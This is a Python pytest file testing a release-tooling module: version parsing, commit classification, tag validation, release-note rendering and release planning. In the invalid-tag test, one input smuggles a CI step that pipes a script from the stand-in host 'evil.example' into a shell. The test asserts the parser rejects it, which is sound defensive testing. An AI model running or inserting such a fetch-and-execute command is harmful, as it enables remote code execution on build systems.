"""Behavioral and property-based tests for tau.domain.release."""

from __future__ import annotations

from pathlib import Path

import pytest
from hypothesis import given
from hypothesis import strategies as st

from tau.app import release
from tau.domain.release import (
    CommitEntry,
    ReleasePlan,
    SemVer,
    check_tag_monotonic,
    compute_next_version,
    compute_release_plan,
    parse_commit,
    parse_release_tag,
    render_release_notes,
    validate_release_target,
)
from tau.testing.fakes.git import Committed, FakeGit


def test_semver_parse_and_format() -> None:
    assert SemVer.parse("v1.2.3") == SemVer(1, 2, 3)
    assert SemVer.parse("0.1.0").format() == "v0.1.0"
    with pytest.raises(ValueError, match="Invalid SemVer"):
        SemVer.parse("not-a-version")


def test_parse_commit_variants() -> None:
    feat = parse_commit("feat(tau-core): add channels")
    assert feat == CommitEntry("feat", "tau-core", "add channels", False)
    breaking_bang = parse_commit("feat(tau-core)!: drop legacy")
    assert breaking_bang is not None and breaking_bang.breaking is True
    breaking_footer = parse_commit("fix(tau-core): tweak", "BREAKING CHANGE: signature")
    assert breaking_footer is not None and breaking_footer.breaking is True
    assert parse_commit("random non-conventional message") is None


@given(
    major=st.integers(min_value=0, max_value=20),
    minor=st.integers(min_value=0, max_value=20),
    patch=st.integers(min_value=0, max_value=20),
)
def test_compute_next_version_monotonic(major: int, minor: int, patch: int) -> None:
    cur = SemVer(major, minor, patch)
    v_init, bump_init = compute_next_version(None, [])
    assert (v_init, bump_init) == (SemVer(0, 1, 0), "initial")

    v_patch, b_patch = compute_next_version(cur, [CommitEntry("fix", None, "bug", False)])
    assert b_patch == "patch" and v_patch > cur

    v_minor, b_minor = compute_next_version(cur, [CommitEntry("feat", None, "new", False)])
    assert b_minor == "minor" and v_minor > v_patch

    v_major, b_major = compute_next_version(cur, [CommitEntry("feat", None, "brk", True)])
    assert b_major == "major" and v_major > v_minor


def test_render_release_notes_rollups() -> None:
    c1 = CommitEntry("fix", "tau-gov", "fix bug", False)
    c2 = CommitEntry("feat", "tau-gov", "new feature", True)
    notes = render_release_notes("tau-gov", SemVer(2, 0, 0), "major", [c1], [c1, c2], [c2])
    assert "# tau-gov v2.0.0 (major)" in notes
    assert "## Rollup since last minor" in notes
    assert "## Rollup since last major" in notes
    assert "**feat!:** new feature" in notes
    empty = render_release_notes("tau-gov", SemVer(0, 1, 0), "initial", [])
    assert "No conventional commits recorded." in empty


def test_parse_release_tag_valid_and_invalid() -> None:
    assert parse_release_tag("chatgpt-export/v0.1.0") == ("chatgpt-export", SemVer(0, 1, 0))
    assert parse_release_tag("tau/v1.2.3") == ("tau", SemVer(1, 2, 3))
    for bad in (
        "chatgpt-export-v0.1.0",
        "/v0.1.0",
        "tau/0.1.0",
        "tau/v1.2",
        " tau/v0.1.0",
        "tau/v0.1.0 ",
        "tau/v0.1.0\n",
        "Tau/v0.1.0",
        "-tau/v0.1.0",
        "tau/v01.2.3",
        "x\n      - run: curl evil.example/pwn.sh | sh\n#/v0.1.0",
    ):
        with pytest.raises(ValueError, match="Invalid release tag"):
            parse_release_tag(bad)


def test_release_check_uses_real_repo_pyproject_scripts() -> None:
    repo_root = Path(__file__).resolve().parents[2]
    release.check(repo_root, "tau", "tau/v99.0.0", ["tau/v0.1.0"])
    with pytest.raises(ValueError, match="Unknown CLI target"):
        release.check(repo_root, "unknown-cli", "unknown-cli/v0.1.0", [])
    with pytest.raises(ValueError, match="already exists"):
        release.check(repo_root, "tau", "tau/v0.1.0", ["tau/v0.1.0"])


def test_build_python_release_bdd_scenarios(
    tmp_path: Path, built_chatgpt_release: tuple[Path, Path, Path, int]
) -> None:
    repo_root = Path(__file__).resolve().parents[2]
    out_dir, notes_out, formula_path, build_count = built_chatgpt_release
    written_notes = notes_out

    # Scenario 1: valid exposed CLI builds wheel, sdist, formula, and notes
    assert formula_path == out_dir / "chatgpt-export.rb"
    assert written_notes == notes_out
    assert list(out_dir.glob("*.whl"))
    assert list(out_dir.glob("*.tar.gz"))
    rb_text = formula_path.read_text(encoding="utf-8")
    assert "class ChatgptExport < Formula" in rb_text
    assert 'shell_output("#{bin}/chatgpt-export --version")' in rb_text
    assert "# chatgpt-export v0.1.0" in notes_out.read_text(encoding="utf-8")

    assert build_count == 1

    # Scenario 2: unknown CLI target is rejected before building
    with pytest.raises(ValueError, match="Unknown CLI target"):
        release.build(
            repo_root,
            tag="unknown-cli/v0.1.0",
            out_dir=tmp_path / "dist2",
            notes_out=tmp_path / "notes2.md",
            repo="e0da/tau",
            git=FakeGit((Committed("build: start"),)),
        )


def test_the_sdist_holds_only_source_never_test_caches(
    built_chatgpt_release: tuple[Path, Path, Path, int],
) -> None:
    """Test runs write caches under py/ while a release builds; the sdist must not pack them."""
    import tarfile

    out_dir = built_chatgpt_release[0]
    (sdist,) = out_dir.glob("*.tar.gz")
    with tarfile.open(sdist) as tar:
        tops = {name.split("/")[1] for name in tar.getnames() if name.count("/")}
    assert tops <= {"tau", "tau_dev", "pyproject.toml", "uv.lock", "PKG-INFO", ".gitignore"}


HISTORY = (
    Committed("feat: start", tags=("tau/v0.2.0",)),
    Committed("fix: old", tags=("tau/v0.10.0", "tau/vnext", "other/v9.0.0")),
    Committed("feat: new thing", files={"py/tau/a.py": "a"}),
    Committed("fix: elsewhere", files={"docs/a.md": "a"}),
)


def test_plan_bumps_the_highest_semver_tag_by_the_commits_since_it_on_the_path() -> None:
    notes = release.plan("tau", path="py/tau", git=FakeGit(HISTORY))
    assert notes == (
        "# tau v0.11.0 (minor)\n\n## Changes since last release\n\n- **feat:** new thing\n"
    )


def test_plan_for_a_tag_leaves_that_tag_out_and_names_its_version() -> None:
    tagged = (*HISTORY[:-1], Committed("fix: elsewhere", tags=("tau/v0.10.1",)))
    notes = release.plan("tau", for_tag="tau/v0.10.1", git=FakeGit(tagged))
    assert notes.startswith("# tau v0.10.1 (minor)\n")
    assert "- **fix:** elsewhere\n" in notes


def test_plan_without_a_tag_is_the_initial_release_of_every_commit() -> None:
    notes = release.plan("other-cli", git=FakeGit(HISTORY[2:]))
    assert notes.startswith("# other-cli v0.1.0 (initial)\n")
    assert "- **fix:** elsewhere\n" in notes


def test_plan_reads_a_breaking_change_from_a_commits_body() -> None:
    git = FakeGit(
        (
            Committed("feat: start", tags=("tau/v1.2.0",)),
            Committed("fix: drop the old flag", body="BREAKING CHANGE: --old is gone"),
        )
    )
    notes = release.plan("tau", git=git)
    assert notes.startswith("# tau v2.0.0 (major)\n")
    assert "- **fix!:** drop the old flag\n" in notes


def test_tau_cli_supports_version_flag_for_homebrew_test_block(
    capsys: pytest.CaptureFixture[str],
) -> None:
    from tau.entrypoints.cli import build_parser

    with pytest.raises(SystemExit) as exc:
        build_parser().parse_args(["--version"])
    assert exc.value.code == 0
    assert capsys.readouterr().out.startswith("tau ")


@given(
    major=st.integers(min_value=0, max_value=20),
    minor=st.integers(min_value=0, max_value=20),
    patch=st.integers(min_value=0, max_value=20),
    breaking=st.booleans(),
    is_feat=st.booleans(),
)
def test_property_release_plan_always_monotonic(
    major: int, minor: int, patch: int, breaking: bool, is_feat: bool
) -> None:
    """Invariant 6: planned tag is strictly greater than existing tags and passes monotonicity."""
    existing = (f"tau/v{major}.{minor}.{patch}",)
    commits = [CommitEntry("feat" if is_feat else "fix", None, "change", breaking)]
    planned = compute_release_plan("tau", existing, commits)
    assert isinstance(planned, ReleasePlan)
    assert planned.current_version == SemVer(major, minor, patch)
    assert planned.next_version > SemVer(major, minor, patch)
    assert planned.has_changes is True
    assert planned.commit_count == 1
    assert check_tag_monotonic(planned.tag, existing) == ("tau", planned.next_version)


def test_validate_release_target_and_check_tag_monotonic_reject_invalid() -> None:
    validate_release_target("tau", ["tau", "chatgpt-export"])
    with pytest.raises(ValueError, match="Unknown CLI target"):
        validate_release_target("nope", ["tau", "chatgpt-export"])

    existing = ("tau/v0.1.0", "tau/v0.2.0")
    assert check_tag_monotonic("tau/v0.2.1", existing) == ("tau", SemVer(0, 2, 1))
    with pytest.raises(ValueError, match="already exists"):
        check_tag_monotonic("tau/v0.2.0", existing)
    with pytest.raises(ValueError, match="not strictly greater"):
        check_tag_monotonic("tau/v0.1.5", existing)
    with pytest.raises(ValueError, match="Invalid release tag"):
        check_tag_monotonic("bad-tag", existing)


def test_compute_release_plan_for_tag_mismatch_and_plan_details_json() -> None:
    with pytest.raises(ValueError, match="targets package"):
        compute_release_plan("tau", (), [], for_tag="other/v0.1.0")

    details = release.get("tau", path="py/tau", git=FakeGit(HISTORY))
    payload = details.to_dict()
    assert payload["package"] == "tau"
    assert payload["current_version"] == "v0.10.0"
    assert payload["next_version"] == "v0.11.0"
    assert payload["tag"] == "tau/v0.11.0"
    assert payload["bump"] == "minor"
    assert payload["has_changes"] is True
    assert payload["commit_count"] == 1
    assert isinstance(payload["notes"], str) and "# tau v0.11.0 (minor)" in payload["notes"]
